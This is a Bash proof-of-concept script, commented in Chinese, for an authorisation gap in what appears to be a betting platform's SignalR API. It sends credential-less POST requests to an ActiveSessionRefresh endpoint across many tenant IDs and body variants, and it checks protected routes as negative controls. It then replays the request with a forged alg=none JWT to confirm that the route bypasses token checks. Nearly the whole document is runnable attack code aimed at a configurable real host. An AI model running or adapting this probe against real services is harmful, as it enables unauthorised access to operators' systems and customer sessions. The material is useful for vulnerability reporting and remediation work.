#!/usr/bin/env bash
# Traders Hub SignalR API：ActiveSessionRefresh 端点缺失鉴权（匿名 500 直达业务层）
# 用法：H=tradershubsignalr.<operator-domain> bash tradershub_activesessionrefresh_unauth.sh
set -u
H="${H:-tradershubsignalr.example.com}"
U="https://$H/api/ActiveSessionRefresh/refreshactivesession"
C=(curl -sk --noproxy '*' --http2 -o /dev/null -w '%{http_code} %{size_download}\n')

echo "== 1) 零凭据打击主判据（期望 500）"
curl -sk --noproxy '*' --http2 -D - -o body1.txt -X POST "$U/1" \
  -H 'Content-Type: application/json' --data-binary '[]' | sed -n '1,8p'
echo "--- body:"; cat body1.txt; echo

echo "== 1b) 各类 tenantIds 变体（期望全部同一 500）"
for t in 0 1 2 999 abc 1.5 -1 na ng tz ao mz cd tg gh; do
  printf '%-6s -> ' "$t"; "${C[@]}" -X POST "$U/$t" -H 'Content-Type: application/json' --data-binary '[]'
done

echo "== 1c) body 变体（期望全部同一 500）"
for b in '["zzq"]' '[""]' '["0"]'; do
  printf '%-10s -> ' "$b"; "${C[@]}" -X POST "$U/1" -H 'Content-Type: application/json' --data-binary "$b"
done

echo "== 2) 阴性对照：同主机其余 REST 应 401 Bearer"
curl -sk --noproxy '*' --http2 -D - -o /dev/null "https://$H/api/Users/GetAllUsers" | sed -n '1,6p'
"${C[@]}" -X POST "https://$H/api/BetSlip/create" -H 'Content-Type: application/json' --data-binary '{}'

echo "== 3) 伪造 alg=none Bearer 重发（仍 500 而非 401 ⇒ 该路由不走 JWT 中间件）"
curl -sk --noproxy '*' --http2 -o body3.txt -w '%{http_code}\n' -X POST "$U/1" \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJ6enEifQ.' \
  --data-binary '[]'
cat body3.txt; echo

# ---- 判读 ----
# 500 {"Error":"Object reference not set to an instance of an object."}  → 已绕过授权进入业务层（命中）
# 401 + www-authenticate: Bearer                                        → 该路由有鉴权（未命中）
# 404                                                                   → 路径/前缀与版本不匹配